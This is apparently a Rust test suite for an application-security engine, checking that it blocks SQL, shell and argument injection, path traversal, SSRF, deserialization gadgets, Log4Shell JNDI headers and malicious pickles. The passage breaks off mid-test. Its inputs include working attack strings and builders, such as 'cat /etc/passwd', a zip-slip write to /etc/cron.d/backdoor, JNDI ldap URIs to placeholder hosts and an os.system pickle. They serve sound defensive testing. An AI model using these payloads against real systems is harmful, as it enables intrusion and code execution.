use std::collections::BTreeMap;

use xdr_appsec_engine::{
    AppProtectionMode, AppSecPolicy, ClientIpTrust, DecodedFrame, DetectorOverride, Engine,
    EvalResult, ExemptionRule, FrameKind, Fuel, MAX_BLOCKED_CLIENT_CIDRS, MIN_FUEL_BUDGET,
    OCSF_CLASS_ENTRY_PATCH, OCSF_CLASS_RASP_DETECTION, PatchTarget, RequestContext, SinkPayload,
    SqlDialect, TAG_CLIENT_IP, TAG_CLIENT_IP_TRUST, TAG_PEER_IP, VERDICT_FLAG_BUDGET_EXCEEDED,
    VERDICT_FLAG_EMIT_EVENT, VERDICT_FLAG_SHOULD_BLOCK, VERDICT_MAGIC, VERDICT_WIRE_LEN,
    VerdictAction, VerdictWire, VirtualPatchRule, VmDetectionReport, WIRE_MAGIC, WIRE_VERSION,
    decode_frame, encode_check_entry_frame, encode_eval_frame, encode_vm_report_frame,
};

fn req_with_params(params: &[&str]) -> RequestContext {
    RequestContext {
        request_id: "req-1".to_string(),
        trace_id: "0123456789abcdef0123456789abcdef".to_string(),
        span_id: "0123456789abcdef".to_string(),
        client_ip: "203.0.113.10".to_string(),
        peer_ip: String::new(),
        client_ip_trust: ClientIpTrust::Untrusted,
        method: "POST".to_string(),
        path: "/api/v1/orders".to_string(),
        route: "/api/v1/orders".to_string(),
        query: String::new(),
        user_id: "u-42".to_string(),
        headers: vec![("User-Agent".to_string(), "test-client/1.0".to_string())],
        param_values: params.iter().map(|s| (*s).to_string()).collect(),
    }
}

/// Builds a minimal valid binary JVM `.class` buffer (`0xCAFEBABE`), including a
/// 2-slot `CONSTANT_Long` entry to verify JVMS §4.4.5 constant-pool indexing.
fn build_test_jvm_class(
    this_class: &str,
    super_class: &str,
    interfaces: &[&str],
    extra_utf8: &[&str],
) -> Vec<u8> {
    enum RawCp<'a> {
        Utf8(&'a str),
        Class(u16),
        Long(i64),
    }

    fn push_utf8<'a>(cp: &mut Vec<RawCp<'a>>, next_idx: &mut u16, s: &'a str) -> u16 {
        let idx = *next_idx;
        cp.push(RawCp::Utf8(s));
        *next_idx += 1;
        idx
    }

    let mut cp: Vec<RawCp<'_>> = Vec::new();
    let mut next_idx: u16 = 1;

    // Add a CONSTANT_Long first (consumes slots 1 and 2!) to test 2-slot skip logic.
    cp.push(RawCp::Long(0x1122_3344_5566_7788));
    next_idx += 2;

    let this_name_idx = push_utf8(&mut cp, &mut next_idx, this_class);
    let this_class_idx = next_idx;
    cp.push(RawCp::Class(this_name_idx));
    next_idx += 1;

    let super_name_idx = push_utf8(&mut cp, &mut next_idx, super_class);
    let super_class_idx = next_idx;
    cp.push(RawCp::Class(super_name_idx));
    next_idx += 1;

    let mut iface_class_indices = Vec::new();
    for iface in interfaces {
        let name_idx = push_utf8(&mut cp, &mut next_idx, iface);
        let cls_idx = next_idx;
        cp.push(RawCp::Class(name_idx));
        next_idx += 1;
        iface_class_indices.push(cls_idx);
    }

    for sym in extra_utf8 {
        push_utf8(&mut cp, &mut next_idx, sym);
    }

    let mut out = Vec::new();
    out.extend_from_slice(&0xCAFE_BABEu32.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes()); // minor
    out.extend_from_slice(&65u16.to_be_bytes()); // major (JDK 21)
    out.extend_from_slice(&next_idx.to_be_bytes()); // constant_pool_count

    for entry in cp {
        match entry {
            RawCp::Utf8(s) => {
                out.push(1);
                out.extend_from_slice(&(s.len() as u16).to_be_bytes());
                out.extend_from_slice(s.as_bytes());
            }
            RawCp::Class(name_idx) => {
                out.push(7);
                out.extend_from_slice(&name_idx.to_be_bytes());
            }
            RawCp::Long(v) => {
                out.push(5);
                out.extend_from_slice(&v.to_be_bytes());
            }
        }
    }

    out.extend_from_slice(&0x0021u16.to_be_bytes()); // ACC_PUBLIC | ACC_SUPER
    out.extend_from_slice(&this_class_idx.to_be_bytes());
    out.extend_from_slice(&super_class_idx.to_be_bytes());
    out.extend_from_slice(&(iface_class_indices.len() as u16).to_be_bytes());
    for idx in iface_class_indices {
        out.extend_from_slice(&idx.to_be_bytes());
    }
    // fields_count, methods_count, attributes_count = 0
    out.extend_from_slice(&[0, 0, 0, 0, 0, 0]);
    out
}

/// Builds a binary Python Pickle protocol 4 payload calling `STACK_GLOBAL(module, attr)`.
fn build_pickle_v4_stack_global(module: &str, attr: &str, arg: &str) -> Vec<u8> {
    let mut body = Vec::new();
    body.push(0x8c); // SHORT_BINUNICODE
    body.push(module.len() as u8);
    body.extend_from_slice(module.as_bytes());
    body.push(0x94); // MEMOIZE

    body.push(0x8c); // SHORT_BINUNICODE
    body.push(attr.len() as u8);
    body.extend_from_slice(attr.as_bytes());
    body.push(0x94); // MEMOIZE

    body.push(0x93); // STACK_GLOBAL
    body.push(0x94); // MEMOIZE

    body.push(0x8c); // SHORT_BINUNICODE
    body.push(arg.len() as u8);
    body.extend_from_slice(arg.as_bytes());
    body.push(0x94); // MEMOIZE

    body.push(0x85); // TUPLE1
    body.push(0x94); // MEMOIZE
    body.push(0x52); // REDUCE
    body.push(0x94); // MEMOIZE
    body.push(b'.'); // STOP

    let mut out = Vec::with_capacity(11 + body.len());
    out.extend_from_slice(&[0x80, 0x04]); // PROTO 4
    out.push(0x95); // FRAME
    out.extend_from_slice(&(body.len() as u64).to_le_bytes());
    out.extend_from_slice(&body);
    out
}

#[test]
fn sql_parameterized_queries_never_false_positive() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();
    let req = req_with_params(&["' OR 1=1 --", "1; DROP TABLE users"]);

    let cases = [
        (SqlDialect::Ansi, "SELECT * FROM users WHERE name = ?"),
        (SqlDialect::MySql, "SELECT * FROM `users` WHERE name = %s"),
        (SqlDialect::Postgres, "SELECT * FROM users WHERE name = $1"),
        (SqlDialect::Sqlite, "SELECT * FROM users WHERE name = :name"),
        (
            SqlDialect::Mssql,
            "SELECT * FROM [dbo].[users] WHERE name = @name",
        ),
    ];

    for (dialect, query) in cases {
        let res = engine.evaluate_sink(
            Some(&req),
            &SinkPayload::Sql {
                dialect,
                query: query.to_string(),
                parameterized: true,
            },
        );
        assert_eq!(
            res.action,
            VerdictAction::Allow,
            "parameterized {dialect:?} query must allow"
        );
    }
}

#[test]
fn sql_all_dialects_detect_token_escape_and_order_by_injection() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // ANSI single-quote escape
    let req = req_with_params(&["alice' OR '1'='1"]);
    let res = engine.evaluate_sink(
        Some(&req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Ansi,
            query: "SELECT * FROM users WHERE name = 'alice' OR '1'='1'".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert_eq!(res.rule_id, "sql.token_escape");

    // MySQL `#` comment escape
    let req = req_with_params(&["admin'#"]);
    let res = engine.evaluate_sink(
        Some(&req),
        &SinkPayload::Sql {
            dialect: SqlDialect::MySql,
            query: "SELECT * FROM users WHERE name = 'admin'#' AND active = 1".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert_eq!(res.rule_id, "sql.token_escape");

    // Postgres dollar-quote escape `$$`
    let req = req_with_params(&["val$$ OR 1=1 --"]);
    let res = engine.evaluate_sink(
        Some(&req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Postgres,
            query: "SELECT * FROM notes WHERE body = $$val$$ OR 1=1 --$$".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert_eq!(res.rule_id, "sql.token_escape");

    // SQLite stacked query
    let req = req_with_params(&["1; ATTACH DATABASE '/tmp/x.db' AS x"]);
    let res = engine.evaluate_sink(
        Some(&req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Sqlite,
            query: "SELECT * FROM items WHERE id = 1; ATTACH DATABASE '/tmp/x.db' AS x".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(res.action, VerdictAction::BlockRequest);

    // MSSQL time-blind WAITFOR DELAY
    let req = req_with_params(&["1; WAITFOR DELAY '0:0:5'"]);
    let res = engine.evaluate_sink(
        Some(&req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Mssql,
            query: "SELECT * FROM [dbo].[orders] WHERE id = 1; WAITFOR DELAY '0:0:5'".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(res.action, VerdictAction::BlockRequest);

    // ORDER BY injection (even inside hybrid parameterized query!)
    let req = req_with_params(&["(SELECT CASE WHEN (1=1) THEN id ELSE name END)"]);
    let res = engine.evaluate_sink(
        Some(&req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Postgres,
            query: "SELECT id, name FROM orders WHERE tenant_id = $1 ORDER BY (SELECT CASE WHEN (1=1) THEN id ELSE name END)"
                .to_string(),
            parameterized: true,
        },
    );
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert_eq!(res.rule_id, "sql.order_by_injection");

    // Safe ORDER BY column expression must allow
    let safe_req = req_with_params(&["created_at DESC"]);
    let safe_res = engine.evaluate_sink(
        Some(&safe_req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Postgres,
            query: "SELECT id FROM orders WHERE tenant_id = $1 ORDER BY created_at DESC"
                .to_string(),
            parameterized: true,
        },
    );
    assert_eq!(safe_res.action, VerdictAction::Allow);

    // Structural fallback without param_values
    let fallback_res = engine.evaluate_sink(
        None,
        &SinkPayload::Sql {
            dialect: SqlDialect::MySql,
            query:
                "SELECT * FROM users WHERE id = 1 UNION ALL SELECT user(), password FROM mysql.user"
                    .to_string(),
            parameterized: false,
        },
    );
    assert_eq!(fallback_res.action, VerdictAction::BlockRequest);
    assert_eq!(fallback_res.rule_id, "sql.union_select");
}

#[test]
fn shell_and_direct_argv_argument_injection_detected() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // Shell metacharacter injection via shell
    let req = req_with_params(&["report.pdf; cat /etc/passwd"]);
    let res = engine.evaluate_sink(
        Some(&req),
        &SinkPayload::CommandExec {
            program: "ls -la report.pdf; cat /etc/passwd".to_string(),
            args: Vec::new(),
            via_shell: true,
        },
    );
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert_eq!(res.rule_id, "cmd.shell_injection");

    // Safe quoted param inside shell command
    let safe_req = req_with_params(&["invoice_2026.pdf"]);
    let safe_res = engine.evaluate_sink(
        Some(&safe_req),
        &SinkPayload::CommandExec {
            program: "ls -la 'invoice_2026.pdf'".to_string(),
            args: Vec::new(),
            via_shell: true,
        },
    );
    assert_eq!(safe_res.action, VerdictAction::Allow);

    // Direct execve `git --upload-pack=...` argument injection
    let git_req = req_with_params(&["--upload-pack=touch /tmp/pwn"]);
    let git_res = engine.evaluate_sink(
        Some(&git_req),
        &SinkPayload::CommandExec {
            program: "/usr/bin/git".to_string(),
            args: vec![
                "ls-remote".to_string(),
                "--upload-pack=touch /tmp/pwn".to_string(),
                "https://example.com/repo.git".to_string(),
            ],
            via_shell: false,
        },
    );
    assert_eq!(git_res.action, VerdictAction::BlockRequest);
    assert_eq!(git_res.rule_id, "cmd.arg_injection");

    // Benign `git -C /srv/repo status` must NOT false-positive
    let git_safe = engine.evaluate_sink(
        Some(&safe_req),
        &SinkPayload::CommandExec {
            program: "/usr/bin/git".to_string(),
            args: vec![
                "-C".to_string(),
                "/srv/repo".to_string(),
                "status".to_string(),
            ],
            via_shell: false,
        },
    );
    assert_eq!(git_safe.action, VerdictAction::Allow);

    // Direct execve `tar --checkpoint-action=exec=...` argument injection
    let tar_req = req_with_params(&["--checkpoint-action=exec=sh /tmp/x.sh"]);
    let tar_res = engine.evaluate_sink(
        Some(&tar_req),
        &SinkPayload::CommandExec {
            program: "tar".to_string(),
            args: vec![
                "-xf".to_string(),
                "archive.tar".to_string(),
                "--checkpoint=1".to_string(),
                "--checkpoint-action=exec=sh /tmp/x.sh".to_string(),
            ],
            via_shell: false,
        },
    );
    assert_eq!(tar_res.action, VerdictAction::BlockRequest);
    assert_eq!(tar_res.rule_id, "cmd.arg_injection");
}

#[test]
fn path_double_url_decode_traversal_and_zip_slip() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // 2-layer URL-encoded path traversal
    let req = req_with_params(&["%252e%252e%252f%252e%252e%252fetc%252fpasswd"]);
    let res = engine.evaluate_sink(
        Some(&req),
        &SinkPayload::FileAccess {
            path: "/var/www/uploads/%252e%252e%252f%252e%252e%252fetc%252fpasswd".to_string(),
            write: false,
            archive_root: None,
        },
    );
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert_eq!(res.rule_id, "path.traversal");

    // Zip-Slip escaping archive_root
    let zip_res = engine.evaluate_sink(
        None,
        &SinkPayload::FileAccess {
            path: "../../etc/cron.d/backdoor".to_string(),
            write: true,
            archive_root: Some("/var/app/extract".to_string()),
        },
    );
    assert_eq!(zip_res.action, VerdictAction::BlockRequest);
    assert_eq!(zip_res.rule_id, "path.zip_slip");

    // Benign archive entry inside archive_root
    let zip_safe = engine.evaluate_sink(
        None,
        &SinkPayload::FileAccess {
            path: "docs/summary.txt".to_string(),
            write: true,
            archive_root: Some("/var/app/extract".to_string()),
        },
    );
    assert_eq!(zip_safe.action, VerdictAction::Allow);

    // Windows ADS
    let ads_res = engine.evaluate_sink(
        None,
        &SinkPayload::FileAccess {
            path: "C:/inetpub/wwwroot/index.jsp::$DATA".to_string(),
            write: false,
            archive_root: None,
        },
    );
    assert_eq!(ads_res.action, VerdictAction::BlockRequest);
    assert_eq!(ads_res.rule_id, "path.windows_unc_or_ads");
}

#[test]
fn ssrf_post_dns_ipv4_mapped_ipv6_imds_and_allowlists() {
    let mut policy = AppSecPolicy::default_compatible();
    policy
        .ssrf_policy
        .allowed_cidrs
        .push("10.50.0.0/16".to_string());
    policy
        .ssrf_policy
        .allowed_hosts
        .push("trusted.internal.svc".to_string());
    let engine = Engine::new(policy).unwrap();

    // IPv4-mapped IPv6 `::ffff:169.254.169.254` must unwrap and block as cloud IMDS
    let mapped_res = engine.evaluate_sink(
        None,
        &SinkPayload::SsrfConnect {
            host_or_url: "http://evil-rebind.example/latest/meta-data/".to_string(),
            resolved_ips: vec!["::ffff:169.254.169.254".to_string()],
            port: 80,
        },
    );
    assert_eq!(mapped_res.action, VerdictAction::BlockRequest);
    assert_eq!(mapped_res.rule_id, "ssrf.cloud_imds");

    // AWS IPv6 IMDS `fd00:ec2::254`
    let v6_imds = engine.evaluate_sink(
        None,
        &SinkPayload::SsrfConnect {
            host_or_url: "http://[fd00:ec2::254]/latest/meta-data/".to_string(),
            resolved_ips: vec!["fd00:ec2::254".to_string()],
            port: 80,
        },
    );
    assert_eq!(v6_imds.action, VerdictAction::BlockRequest);
    assert_eq!(v6_imds.rule_id, "ssrf.cloud_imds");

    // Decimal IP literal `2852039166` == `169.254.169.254`
    let dec_imds = engine.evaluate_sink(
        None,
        &SinkPayload::SsrfConnect {
            host_or_url: "http://2852039166/latest/meta-data/".to_string(),
            resolved_ips: Vec::new(),
            port: 80,
        },
    );
    assert_eq!(dec_imds.action, VerdictAction::BlockRequest);
    assert_eq!(dec_imds.rule_id, "ssrf.cloud_imds");

    // Allowlisted CIDR & host
    let allowed_cidr = engine.evaluate_sink(
        None,
        &SinkPayload::SsrfConnect {
            host_or_url: "http://metrics.cluster.local/scrape".to_string(),
            resolved_ips: vec!["10.50.1.22".to_string()],
            port: 9090,
        },
    );
    assert_eq!(allowed_cidr.action, VerdictAction::Allow);

    let allowed_host = engine.evaluate_sink(
        None,
        &SinkPayload::SsrfConnect {
            host_or_url: "http://trusted.internal.svc:8080/health".to_string(),
            resolved_ips: vec!["192.168.10.5".to_string()],
            port: 8080,
        },
    );
    assert_eq!(allowed_host.action, VerdictAction::Allow);

    // Public IP allowed
    let public_res = engine.evaluate_sink(
        None,
        &SinkPayload::SsrfConnect {
            host_or_url: "https://api.example.org/v1".to_string(),
            resolved_ips: vec!["93.184.216.34".to_string()],
            port: 443,
        },
    );
    assert_eq!(public_res.action, VerdictAction::Allow);
}

#[test]
fn jvm_class_binary_memshell_detected_despite_benign_name() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // Crafted valid `0xCAFEBABE` class disguised as benign `com/corp/OrderCacheHelper`,
    // implementing `javax/servlet/Filter` and referencing `java/lang/ProcessBuilder`.
    let bytecode = build_test_jvm_class(
        "com/corp/OrderCacheHelper",
        "java/lang/Object",
        &["javax/servlet/Filter"],
        &["java/lang/ProcessBuilder", "start"],
    );

    // Codeless dynamic load -> MUST block!
    let memshell_res = engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.OrderCacheHelper".to_string(),
            has_code_source: false,
            bytecode: bytecode.clone(),
        },
    );
    assert_eq!(memshell_res.action, VerdictAction::BlockRequest);
    assert_eq!(memshell_res.rule_id, "jvm.memshell.bytecode");

    // Legitimate on-disk JAR class (`has_code_source: true`) -> Allow!
    let on_disk_res = engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.OrderCacheHelper".to_string(),
            has_code_source: true,
            bytecode,
        },
    );
    assert_eq!(on_disk_res.action, VerdictAction::Allow);

    // Codeless Filter WITHOUT exec sink -> audited at startup (`req == None`) in Compatible to
    // prevent Spring CGLIB web proxy breakage (`REV-C03`), blocked mid-request (`req.is_some()`)
    // in Compatible, blocked in Enforcing regardless of `req`, and audited in ObserveOnly.
    let passive_filter = build_test_jvm_class(
        "com/corp/DynamicProxyFilter",
        "java/lang/Object",
        &["jakarta/servlet/Filter"],
        &["doFilter"],
    );
    let compat_startup = engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.DynamicProxyFilter".to_string(),
            has_code_source: false,
            bytecode: passive_filter.clone(),
        },
    );
    assert_eq!(compat_startup.action, VerdictAction::AuditWouldBlock);
    assert_eq!(
        compat_startup.rule_id,
        "jvm.memshell.codeless_web_component"
    );

    let active_req = req_with_params(&[]);
    let compat_mid_req = engine.evaluate_sink(
        Some(&active_req),
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.DynamicProxyFilter".to_string(),
            has_code_source: false,
            bytecode: passive_filter.clone(),
        },
    );
    assert_eq!(compat_mid_req.action, VerdictAction::BlockRequest);
    assert_eq!(
        compat_mid_req.rule_id,
        "jvm.memshell.codeless_web_component"
    );

    let mut observe_policy = AppSecPolicy::default_compatible();
    observe_policy.mode = AppProtectionMode::ObserveOnly;
    let observe_engine = Engine::new(observe_policy).unwrap();
    let observe_res = observe_engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.DynamicProxyFilter".to_string(),
            has_code_source: false,
            bytecode: passive_filter.clone(),
        },
    );
    assert_eq!(observe_res.action, VerdictAction::AuditWouldBlock);
    assert_eq!(observe_res.rule_id, "jvm.memshell.codeless_web_component");

    let mut enforcing_policy = AppSecPolicy::default_compatible();
    enforcing_policy.mode = AppProtectionMode::Enforcing;
    let enforcing_engine = Engine::new(enforcing_policy).unwrap();
    let enforce_res = enforcing_engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.DynamicProxyFilter".to_string(),
            has_code_source: false,
            bytecode: passive_filter,
        },
    );
    assert_eq!(enforce_res.action, VerdictAction::BlockRequest);
}

#[test]
fn python_pickle_v4_stack_global_and_v0_global_detected() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // Real binary Pickle v4 `STACK_GLOBAL` `posix.system`
    let v4_payload = build_pickle_v4_stack_global("posix", "system", "id");
    let v4_res = engine.evaluate_sink(None, &SinkPayload::PythonPickle { data: v4_payload });
    assert_eq!(v4_res.action, VerdictAction::BlockRequest);
    assert_eq!(v4_res.rule_id, "python.pickle.rce_opcode");

    // Real binary Pickle v0 `GLOBAL` `os.system`
    let v0_payload = b"cos\nsystem\n(S'id'\ntR.".to_vec();
    let v0_res = engine.evaluate_sink(None, &SinkPayload::PythonPickle { data: v0_payload });
    assert_eq!(v0_res.action, VerdictAction::BlockRequest);
    assert_eq!(v0_res.rule_id, "python.pickle.rce_opcode");

    // Safe Pickle v4 invoking `datetime.datetime`
    let safe_v4 = build_pickle_v4_stack_global("datetime", "datetime", "2026-01-01");
    let safe_res = engine.evaluate_sink(None, &SinkPayload::PythonPickle { data: safe_v4 });
    assert_eq!(safe_res.action, VerdictAction::Allow);
}

#[test]
fn deser_gadgets_and_jndi_detected() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    let gadget_res = engine.evaluate_sink(
        None,
        &SinkPayload::DeserTarget {
            runtime: "jvm".to_string(),
            type_name: "org.apache.commons.collections.functors.InvokerTransformer".to_string(),
            hierarchy: vec!["java.lang.Object".to_string()],
            jndi_uri: String::new(),
        },
    );
    assert_eq!(gadget_res.action, VerdictAction::BlockRequest);
    assert_eq!(gadget_res.rule_id, "deser.gadget_chain");

    let jndi_res = engine.evaluate_sink(
        None,
        &SinkPayload::DeserTarget {
            runtime: "jvm".to_string(),
            type_name: String::new(),
            hierarchy: Vec::new(),
            jndi_uri: "ldap://198.51.100.9:1389/Exploit".to_string(),
        },
    );
    assert_eq!(jndi_res.action, VerdictAction::BlockRequest);
    assert_eq!(jndi_res.rule_id, "deser.jndi_injection");

    // Plain PriorityQueue without dangerous comparator is allowed
    let safe_pq = engine.evaluate_sink(
        None,
        &SinkPayload::DeserTarget {
            runtime: "jvm".to_string(),
            type_name: "java.util.PriorityQueue".to_string(),
            hierarchy: vec!["java.util.AbstractQueue".to_string()],
            jndi_uri: String::new(),
        },
    );
    assert_eq!(safe_pq.action, VerdictAction::Allow);
}

#[test]
fn virtual_patch_bounded_dfa_modes_exemptions_and_vm_reports() {
    let mut policy = AppSecPolicy::default_compatible();
    policy.virtual_patches.push(VirtualPatchRule {
        id: "vp.log4shell.jndi".to_string(),
        ioa_id: "IOA-APP-VP-44228".to_string(),
        enabled: true,
        route_prefix: Some("/api/".to_string()),
        method: None,
        targets: vec![PatchTarget::Header, PatchTarget::Query, PatchTarget::Param],
        literals: vec!["${".to_string()],
        dfa_pattern: Some(r"\$\{\s*(?i:jndi|lower|upper)\s*:".to_string()),
        block_in_compatible: true,
        http_status: 403,
    });

    let engine = Engine::new(policy.clone()).unwrap();
    let mut req = req_with_params(&["normal"]);
    req.headers.push((
        "X-Api-Version".to_string(),
        "${jndi:ldap://198.51.100.1/a}".to_string(),
    ));

    let hit = engine.check_entry(&req);
    assert_eq!(hit.action, VerdictAction::BlockRequest);
    assert_eq!(hit.rule_id, "vp.log4shell.jndi");
    assert_eq!(hit.class_uid, OCSF_CLASS_ENTRY_PATCH);
    assert_eq!(hit.http_status, 403);

    // ObserveOnly converts BlockRequest into AuditWouldBlock
    let mut observe_policy = policy.clone();
    observe_policy.mode = AppProtectionMode::ObserveOnly;
    let observe_engine = Engine::new(observe_policy).unwrap();
    let obs_hit = observe_engine.check_entry(&req);
    assert_eq!(obs_hit.action, VerdictAction::AuditWouldBlock);
    assert_eq!(obs_hit.enforcement_action, "would_block");
    assert_eq!(obs_hit.http_status, 200);

    // Exemption suppresses rule on matching route
    let mut exempt_policy = policy.clone();
    exempt_policy.exemptions.push(ExemptionRule {
        rule_or_detector_id: Some("vp.log4shell.jndi".to_string()),
        route_prefix: Some("/api/v1/orders".to_string()),
        target_prefix: None,
    });
    let exempt_engine = Engine::new(exempt_policy).unwrap();
    assert_eq!(exempt_engine.check_entry(&req).action, VerdictAction::Allow);

    // Pathological DFA pattern exceeding 256 KiB dense DFA limit is rejected at policy load
    let mut bad_policy = AppSecPolicy::default_compatible();
    bad_policy.virtual_patches.push(VirtualPatchRule {
        id: "vp.huge.dfa".to_string(),
        ioa_id: String::new(),
        enabled: true,
        route_prefix: None,
        method: None,
        targets: vec![PatchTarget::Query],
        literals: Vec::new(),
        dfa_pattern: Some(r"[a-z]{1,400}[0-9]{1,400}[a-z]{1,400}".to_string()),
        block_in_compatible: true,
        http_status: 403,
    });
    assert!(Engine::new(bad_policy).is_err());

    // Path B VM report adjudication + detector_modes override
    let mut override_policy = AppSecPolicy::default_compatible();
    override_policy.runtime_overrides.detector_modes = BTreeMap::from([(
        "nodejs.proto_pollution.gadget".to_string(),
        DetectorOverride::Enforce,
    )]);
    let vm_engine = Engine::new(override_policy).unwrap();
    let vm_report = VmDetectionReport {
        runtime: "nodejs".to_string(),
        detector_id: "nodejs.proto_pollution.gadget".to_string(),
        category: "prototype_pollution".to_string(),
        high_confidence: true,
        summary: "Object.prototype.shell polluted".to_string(),
        evidence: "Object.prototype.shell".to_string(),
        stack_frames: vec!["merge (/app/util.js:12)".to_string()],
        dump_id: "dump-abc123".to_string(),
    };
    let vm_res = vm_engine.adjudicate_vm_report(Some(&req), &vm_report);
    assert_eq!(vm_res.action, VerdictAction::BlockRequest);
    assert_eq!(vm_res.class_uid, OCSF_CLASS_RASP_DETECTION);
    assert_eq!(vm_res.dump_id.as_deref(), Some("dump-abc123"));
}

#[test]
fn fuel_exhaustion_fails_open_without_panic() {
    // Direct Fuel meter check
    let mut meter = Fuel::new(10);
    assert!(meter.consume(6).is_ok());
    assert_eq!(meter.consumed(), 6);
    assert_eq!(meter.remaining(), 4);
    assert!(meter.consume(5).is_err());
    assert_eq!(meter.remaining(), 0);

    // Engine fail-open on oversized input exceeding MIN_FUEL_BUDGET (coarse 1/64B string metering)
    let mut policy = AppSecPolicy::default_compatible();
    policy.fuel_budget = MIN_FUEL_BUDGET;
    let engine = Engine::new(policy).unwrap();

    let huge_query = format!("SELECT * FROM t WHERE a = '{}'", "A".repeat(80_000));
    let res = engine.evaluate_sink(
        None,
        &SinkPayload::Sql {
            dialect: SqlDialect::Ansi,
            query: huge_query,
            parameterized: false,
        },
    );
    assert_eq!(res.action, VerdictAction::FailOpenBudget);
    assert_eq!(res.http_status, 200);
    assert_eq!(res.enforcement_action, "fail_open_budget");

    let wire = VerdictWire::from_eval_result(&res);
    assert_eq!(wire.flags & VERDICT_FLAG_SHOULD_BLOCK, 0);
    assert_ne!(wire.flags & VERDICT_FLAG_EMIT_EVENT, 0);
    assert_ne!(wire.flags & VERDICT_FLAG_BUDGET_EXCEEDED, 0);
}

#[test]
fn wire_tlv_and_64b_verdict_round_trip() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();
    let req = req_with_params(&["admin' OR 1=1 --"]);

    // 1. EvalLexicalSink round-trip for SQL
    let sql_sink = SinkPayload::Sql {
        dialect: SqlDialect::MySql,
        query: "SELECT * FROM users WHERE name = 'admin' OR 1=1 --'".to_string(),
        parameterized: false,
    };
    let frame = encode_eval_frame(Some(&req), &sql_sink);
    let decoded = decode_frame(&frame).unwrap();
    assert_eq!(
        decoded,
        DecodedFrame::EvalLexicalSink {
            request: Some(req.clone()),
            sink: sql_sink,
            flags: 0,
        }
    );
    let eval_res = engine.evaluate_wire(&frame).unwrap();
    assert_eq!(eval_res.action, VerdictAction::BlockRequest);

    // 2. EvalLexicalSink round-trip for DeserTarget (both type_name, hierarchy, and jndi_uri)
    let deser_sink = SinkPayload::DeserTarget {
        runtime: "jvm".to_string(),
        type_name: "com.sun.rowset.JdbcRowSetImpl".to_string(),
        hierarchy: vec!["javax.sql.rowset.BaseRowSet".to_string()],
        jndi_uri: "ldap://198.51.100.2/Obj".to_string(),
    };
    let deser_frame = encode_eval_frame(None, &deser_sink);
    assert_eq!(
        decode_frame(&deser_frame).unwrap(),
        DecodedFrame::EvalLexicalSink {
            request: None,
            sink: deser_sink,
            flags: 0,
        }
    );
    assert_eq!(
        engine.evaluate_wire(&deser_frame).unwrap().action,
        VerdictAction::BlockRequest
    );

    // 3. ReportVmDetection round-trip
    let vm_report = VmDetectionReport {
        runtime: "python".to_string(),
        detector_id: "python.ssti.jinja2_dunder".to_string(),
        category: "ssti".to_string(),
        high_confidence: true,
        summary: "Jinja2 __globals__ chain accessed".to_string(),
        evidence: "{{cycler.__init__.__globals__.os}}".to_string(),
        stack_frames: vec!["render (/app/views.py:42)".to_string()],
        dump_id: "dump-99".to_string(),
    };
    let vm_frame = encode_vm_report_frame(Some(&req), &vm_report);
    assert_eq!(
        decode_frame(&vm_frame).unwrap(),
        DecodedFrame::ReportVmDetection {
            request: Some(req.clone()),
            report: vm_report,
            flags: 0,
        }
    );
    let vm_res = engine.evaluate_wire(&vm_frame).unwrap();
    assert_eq!(vm_res.action, VerdictAction::BlockRequest);
    assert_eq!(vm_res.dump_id.as_deref(), Some("dump-99"));

    // 4. CheckEntry round-trip
    let entry_frame = encode_check_entry_frame(&req);
    assert_eq!(
        decode_frame(&entry_frame).unwrap(),
        DecodedFrame::CheckEntry {
            request: req,
            flags: 0,
        }
    );
    assert_eq!(
        engine.evaluate_wire(&entry_frame).unwrap().action,
        VerdictAction::Allow
    );

    // 5. VerdictWire exact 64B round-trip (including UTF-8 truncation safety)
    let long_eval = EvalResult {
        action: VerdictAction::BlockRequest,
        http_status: 403,
        rule_id: "rule.extremely_long_identifier_for_truncation_test".to_string(),
        ioa_id: "IOA-APP-LONG-IDENTIFIER-9999".to_string(),
        category: "sql_injection".to_string(),
        enforcement_action: "block_request",
        detail: "test".to_string(),
        evidence: "test".to_string(),
        fuel_consumed: 1234,
        class_uid: OCSF_CLASS_RASP_DETECTION,
        dump_id: None,
    };
    let wire = VerdictWire::from_eval_result(&long_eval);
    let raw = wire.to_bytes();
    assert_eq!(raw.len(), VERDICT_WIRE_LEN);
    assert_eq!(&raw[0..4], VERDICT_MAGIC);

    let parsed = VerdictWire::from_bytes(&raw).unwrap();
    assert_eq!(parsed, wire);
    assert_eq!(parsed.action, VerdictAction::BlockRequest);
    assert_eq!(parsed.http_status, 403);
    assert_ne!(parsed.flags & VERDICT_FLAG_SHOULD_BLOCK, 0);
